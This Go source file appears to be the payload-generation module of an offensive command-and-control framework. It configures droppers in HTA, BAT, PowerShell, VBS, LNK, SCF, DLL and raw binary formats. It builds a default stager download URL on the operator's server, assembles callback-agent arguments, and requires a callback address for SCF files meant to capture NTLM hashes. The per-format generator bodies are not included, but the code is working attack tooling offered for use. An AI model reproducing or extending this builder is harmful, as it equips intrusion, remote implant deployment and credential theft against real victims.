package payload

import (
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"net"
	"net/url"
	"os"
	"strings"
)

type PayloadType string

const (
	TypeHTA PayloadType = "hta"
	TypeBAT PayloadType = "bat"
	TypePS1 PayloadType = "ps1"
	TypeVBS PayloadType = "vbs"
	TypeLNK PayloadType = "lnk"
	TypeSCF PayloadType = "scf"
	TypeDLL PayloadType = "dll"
	TypeBIN PayloadType = "bin"
)

func ValidTypes() []PayloadType {
	return []PayloadType{TypeHTA, TypeBAT, TypePS1, TypeVBS, TypeLNK, TypeSCF, TypeDLL, TypeBIN}
}

type Config struct {
	Type                  PayloadType
	Server                string
	Fingerprint           string
	Transport             string
	NoTLS                 bool
	Callback              string
	Download              string
	DownloadSHA256        string
	AllowInsecureDownload bool
	Embed                 string
	Stager                string
	Output                string
	DLLName               string
}

func Generate(cfg Config) ([]byte, error) {
	if err := validateConfig(cfg); err != nil {
		return nil, err
	}
	if usesDownload(cfg) {
		download, err := resolveDownloadURL(cfg)
		if err != nil {
			return nil, err
		}
		digest, err := resolveDownloadSHA256(cfg)
		if err != nil {
			return nil, err
		}
		cfg.Download = download
		cfg.DownloadSHA256 = digest
	}
	switch cfg.Type {
	case TypeHTA:
		return generateHTA(cfg)
	case TypeBAT:
		return generateBAT(cfg)
	case TypePS1:
		return generatePS1(cfg)
	case TypeVBS:
		return generateVBS(cfg)
	case TypeLNK:
		return generateLNK(cfg)
	case TypeSCF:
		return generateSCF(cfg)
	case TypeDLL:
		return generateDLL(cfg)
	case TypeBIN:
		return generateBIN(cfg)
	default:
		return nil, fmt.Errorf("unsupported payload type: %q (valid: %s)", cfg.Type, formatValidTypes())
	}
}

func validateConfig(cfg Config) error {
	switch cfg.Type {
	case TypeSCF:
		if cfg.Callback == "" {
			return fmt.Errorf("--callback is required for SCF payloads (IP[:port] for NTLM hash capture)")
		}
	case TypeLNK:
		if cfg.Server == "" && cfg.Callback == "" {
			return fmt.Errorf("--server or --callback is required for LNK payloads")
		}
	case TypeDLL:
		if cfg.Embed == "" {
			return fmt.Errorf("--embed is required for DLL payloads; unverifiable download mode is disabled")
		}
	case TypeBIN:
		if cfg.Embed == "" {
			return fmt.Errorf("--embed is required for BIN payloads; unverifiable download mode is disabled")
		}
	default:
		if cfg.Server == "" {
			return fmt.Errorf("--server is required for %s payloads", cfg.Type)
		}
	}
	if cfg.Embed != "" && cfg.Stager != "" {
		return fmt.Errorf("cannot use both --embed and --stager")
	}
	if cfg.Embed != "" {
		if _, err := os.Stat(cfg.Embed); err != nil {
			return fmt.Errorf("embed file not found: %s", cfg.Embed)
		}
	}
	if cfg.Stager != "" {
		if _, err := os.Stat(cfg.Stager); err != nil {
			return fmt.Errorf("stager file not found: %s", cfg.Stager)
		}
	}
	return nil
}

func buildAgentArgs(cfg Config) string {
	parts := []string{cfg.Server}
	if cfg.Fingerprint != "" {
		parts = append(parts, "-fp", cfg.Fingerprint)
	}
	if cfg.NoTLS {
		parts = append(parts, "-no-tls")
	}
	if cfg.Transport != "" && cfg.Transport != "raw" {
		parts = append(parts, "-t", cfg.Transport)
	}
	return strings.Join(parts, " ")
}

func usesDownload(cfg Config) bool {
	switch cfg.Type {
	case TypeHTA, TypeBAT, TypePS1, TypeVBS:
		return cfg.Embed == ""
	case TypeLNK:
		return cfg.Server != ""
	default:
		return false
	}
}

func resolveDownloadURL(cfg Config) (string, error) {
	rawURL := cfg.Download
	if rawURL == "" {
		host := serverHost(cfg.Server)
		if strings.Contains(host, ":") && net.ParseIP(host) != nil {
			host = "[" + host + "]"
		}
		rawURL = fmt.Sprintf("https://%s/stager.exe", host)
	}

	u, err := url.ParseRequestURI(rawURL)
	if err != nil || u.Host == "" {
		return "", fmt.Errorf("invalid --download URL %q", rawURL)
	}
	switch strings.ToLower(u.Scheme) {
	case "https":
		return rawURL, nil
	case "http":
		if !cfg.AllowInsecureDownload {
			return "", fmt.Errorf("plain HTTP download requires --allow-insecure-download")
		}
		return rawURL, nil
	default:
		return "", fmt.Errorf("--download URL must use https (or http with --allow-insecure-download)")
	}
}

func serverHost(server string) string {
	if host, _, err := net.SplitHostPort(server); err == nil {
		return host
	}
	if strings.Count(server, ":") == 1 {
		host, _, _ := strings.Cut(server, ":")
		return host
	}
	return strings.Trim(server, "[]")
}

func resolveDownloadSHA256(cfg Config) (string, error) {
	digest := ""
	if cfg.DownloadSHA256 != "" {
		decoded, err := hex.DecodeString(cfg.DownloadSHA256)
		if err != nil || len(decoded) != sha256.Size {
			return "", fmt.Errorf("--download-sha256 must be exactly 64 hexadecimal characters")
		}
		digest = hex.EncodeToString(decoded)
	}

	if cfg.Stager != "" {
		data, err := os.ReadFile(cfg.Stager)
		if err != nil {
			return "", fmt.Errorf("read stager file: %w", err)
		}
		actual := fmt.Sprintf("%x", sha256.Sum256(data))
		if digest != "" && !strings.EqualFold(digest, actual) {
			return "", fmt.Errorf("--download-sha256 does not match --stager contents")
		}
		digest = actual
	}

	if digest == "" {
		return "", fmt.Errorf("--download-sha256 or --stager is required for download payloads")
	}
	return digest, nil
}

func loadEmbeddedBinary(path string) (string, error) {
	data, err := os.ReadFile(path)
	if err != nil {
		return "", fmt.Errorf("read embed file: %w", err)
	}
	return base64.StdEncoding.EncodeToString(data), nil
}

func formatValidTypes() string {
	names := make([]string, len(ValidTypes()))
	for i, t := range ValidTypes() {
		names[i] = string(t)
	}
	return strings.Join(names, ", ")
}
